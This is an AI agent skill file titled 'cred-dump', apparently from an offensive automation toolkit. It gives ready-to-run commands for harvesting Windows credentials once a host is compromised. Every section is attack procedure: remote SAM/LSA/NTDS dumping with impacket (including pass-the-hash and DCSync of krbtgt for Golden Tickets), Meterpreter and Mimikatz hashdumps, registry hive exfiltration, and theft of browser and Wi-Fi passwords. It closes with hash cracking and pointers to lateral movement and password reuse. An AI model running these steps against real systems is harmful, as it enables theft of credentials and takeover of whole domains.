---
name: cred-dump
description: "Invoke this skill after gaining admin/SYSTEM access on a Windows host. Dumps credentials from LSASS, SAM database, LSA secrets, NTDS.dit (DC), cached domain logons, and browser saved passwords. Uses impacket secretsdump, MSF hashdump, and manual techniques."
---

# cred-dump: credential harvesting from Windows

## Quick method selector

```
Have local admin + SMB access (no shell needed) → Section A (secretsdump remote)
Have Meterpreter SYSTEM session             → Section B (MSF hashdump)
Have cmd.exe shell as SYSTEM               → Section C (manual reg dump)
Have Domain Admin + DC access              → Section D (NTDS.dit dump)
Have any shell on domain-joined machine    → Section E (cached/browser creds)
```

## A. Impacket secretsdump (remote — no agent needed)

```bash
DOMAIN="DOMAIN"
USER="Administrator"
PASS="Password123!"
DC_IP="10.0.0.1"
HOST="TARGET_IP"

# Dump SAM + LSA secrets + cached credentials remotely
python3 -m impacket.examples.secretsdump \
  "$DOMAIN/$USER:$PASS@$HOST" \
  -outputfile /workspace/creds/dump-$HOST

# If using NTLM hash (Pass-the-Hash):
HASH="aad3b435b51404eeaad3b435b51404ee:NTLM_HASH_HERE"
python3 -m impacket.examples.secretsdump \
  "$DOMAIN/$USER@$HOST" \
  -hashes "$HASH" \
  -outputfile /workspace/creds/dump-pth-$HOST

# NTDS.dit from DC (gets ALL domain hashes):
python3 -m impacket.examples.secretsdump \
  "$DOMAIN/$USER:$PASS@$DC_IP" \
  -just-dc \
  -outputfile /workspace/creds/ntds-dump

echo "[*] Hashes saved to /workspace/creds/"
ls -la /workspace/creds/
```

## B. MSF hashdump (via Meterpreter)

```bash
SESSION_ID="SESSION_NUMBER"

# Local SAM dump (requires SYSTEM)
msf-exec "sessions -i $SESSION_ID; getsystem; hashdump"

# Kiwi (Mimikatz in MSF — requires SYSTEM x64)
msf-exec "sessions -i $SESSION_ID; \
  getsystem; \
  load kiwi; \
  creds_all; \
  lsa_dump_sam; \
  lsa_dump_secrets"

# Post module: credential dump
msf-exec "use post/windows/gather/hashdump; set SESSION $SESSION_ID; run"
msf-exec "use post/windows/gather/smart_hashdump; set SESSION $SESSION_ID; run"

# Cached domain logons (mscash2 hashes)
msf-exec "use post/windows/gather/cachedump; set SESSION $SESSION_ID; run"

# Credentials from memory (cleartext passwords)
msf-exec "use post/windows/gather/credentials/credential_collector; set SESSION $SESSION_ID; run"
```

## C. Manual SAM dump via cmd.exe (SYSTEM shell)

```bash
# Via remote shell (impacket wmiexec, PsExec, etc.):

# Method 1: reg save (works if SYSTEM)
# Execute on remote:
CMD1='reg save HKLM\SAM C:\Windows\Temp\sam.hive && reg save HKLM\SYSTEM C:\Windows\Temp\sys.hive && reg save HKLM\SECURITY C:\Windows\Temp\sec.hive'

# Download files
python3 -m impacket.examples.wmiexec "$DOMAIN/$USER:$PASS@$HOST" "$CMD1"
python3 -m impacket.examples.smbclient "$DOMAIN/$USER:$PASS@$HOST" \
  -c "get C:\Windows\Temp\sam.hive /workspace/creds/sam.hive; \
      get C:\Windows\Temp\sys.hive /workspace/creds/sys.hive; \
      get C:\Windows\Temp\sec.hive /workspace/creds/sec.hive"

# Parse locally
python3 -m impacket.examples.secretsdump \
  -sam /workspace/creds/sam.hive \
  -system /workspace/creds/sys.hive \
  -security /workspace/creds/sec.hive \
  LOCAL \
  -outputfile /workspace/creds/local-dump

# Method 2: Volume Shadow Copy (bypass file locks on NTDS.dit)
CMD_VSS='vssadmin create shadow /for=C: 2>&1'
# Then copy \\\\.\\HarddiskVolumeShadowCopyX\\Windows\\NTDS\\ntds.dit
```

## D. NTDS.dit dump (Domain Controller — ALL domain hashes)

```bash
DC_IP="10.0.0.1"
DOMAIN="CORP"
DA_USER="administrator"
DA_PASS="DomainAdminPass!"

# Method 1: secretsdump -just-dc (uses DRSUAPI — most reliable)
python3 -m impacket.examples.secretsdump \
  "$DOMAIN/$DA_USER:$DA_PASS@$DC_IP" \
  -just-dc-ntlm \
  -outputfile /workspace/creds/domain-hashes

# Method 2: DCSync (replicate specific users)
python3 -m impacket.examples.secretsdump \
  "$DOMAIN/$DA_USER:$DA_PASS@$DC_IP" \
  -just-dc-user "krbtgt" \
  -outputfile /workspace/creds/krbtgt   # for Golden Ticket

# Parse output: extract NTLM hashes
grep ":::" /workspace/creds/domain-hashes.ntds | head -20
# Format: username:RID:LM_HASH:NTLM_HASH:::

# Count total accounts
wc -l /workspace/creds/domain-hashes.ntds
```

## E. Browser + app credentials (from shell)

```bash
# Via MSF post modules:
msf-exec "use post/multi/gather/browser_cache; set SESSION SESSION_ID; run"
msf-exec "use post/windows/gather/credentials/edge_chromium; set SESSION SESSION_ID; run"
msf-exec "use post/windows/gather/credentials/chrome; set SESSION SESSION_ID; run"
msf-exec "use post/windows/gather/credentials/firefox; set SESSION SESSION_ID; run"

# Via cmd.exe (copy and parse locally):
# Chrome passwords
# C:\Users\USER\AppData\Local\Google\Chrome\User Data\Default\Login Data

# Windows Credential Manager
# cmdkey /list   (shows stored creds)
# via MSF: use post/windows/gather/credentials/windows_autologin

# WiFi passwords
# netsh wlan show profile name="SSID" key=clear

# PowerShell history (may contain plaintext commands with passwords)
# Get-Content C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt
```

## F. Hash cracking (offline)

```bash
# Extract NTLM hashes from dump
grep ":::" /workspace/creds/domain-hashes.ntds | awk -F: '{print $4}' | sort -u \
  > /workspace/creds/ntlm-hashes.txt

# Crack with hashcat (mode 1000 = NTLM)
# hashcat -m 1000 /workspace/creds/ntlm-hashes.txt \
#   /usr/share/wordlists/rockyou.txt \
#   -r /usr/share/hashcat/rules/best64.rule \
#   --quiet -o /workspace/creds/cracked.txt

# If hashcat not in container, use john
# john --format=NT /workspace/creds/ntlm-hashes.txt \
#   --wordlist=/usr/share/wordlists/rockyou.txt \
#   --pot=/workspace/creds/john.pot

# Quick check: known weak hashes
python3 - << 'EOF'
import hashlib

weak_passwords = ["Password1","Password123!","Welcome1","Passw0rd","Admin123",
                  "Company2024!","qwerty","abc123","letmein","changeme",""]
target_hashes = set(open("/workspace/creds/ntlm-hashes.txt").read().splitlines())

for pwd in weak_passwords:
    # NT hash = MD4(UTF-16LE(password))
    import hashlib
    nt = hashlib.new('md4', pwd.encode('utf-16le')).hexdigest()
    if nt in target_hashes:
        print(f"[!!!] CRACKED: {pwd} → {nt}")
EOF
```

## G. After credential dump

```bash
mkdir -p /workspace/creds/
# Parse and organize:
python3 - << 'EOF'
import os, re

dump_files = [f"/workspace/creds/{f}" for f in os.listdir("/workspace/creds/") 
              if f.endswith(".ntds") or f.endswith(".sam")]
all_hashes = []
for f in dump_files:
    for line in open(f):
        if ":::" in line:
            parts = line.strip().split(":")
            if len(parts) >= 4:
                all_hashes.append({"user": parts[0], "ntlm": parts[3]})

print(f"[*] Total hashes collected: {len(all_hashes)}")
print(f"[*] Unique NTLMs: {len(set(h['ntlm'] for h in all_hashes))}")

# Flag empty/blank password hash
BLANK_NTLM = "31d6cfe0d16ae931b73c59d7e0c089c0"
blank_users = [h['user'] for h in all_hashes if h['ntlm'] == BLANK_NTLM]
if blank_users:
    print(f"[!!!] Blank password users: {blank_users}")
EOF

# → Use hashes in pass-the-x skill for lateral movement
# → Crack and use cleartext for other systems (password reuse)
```
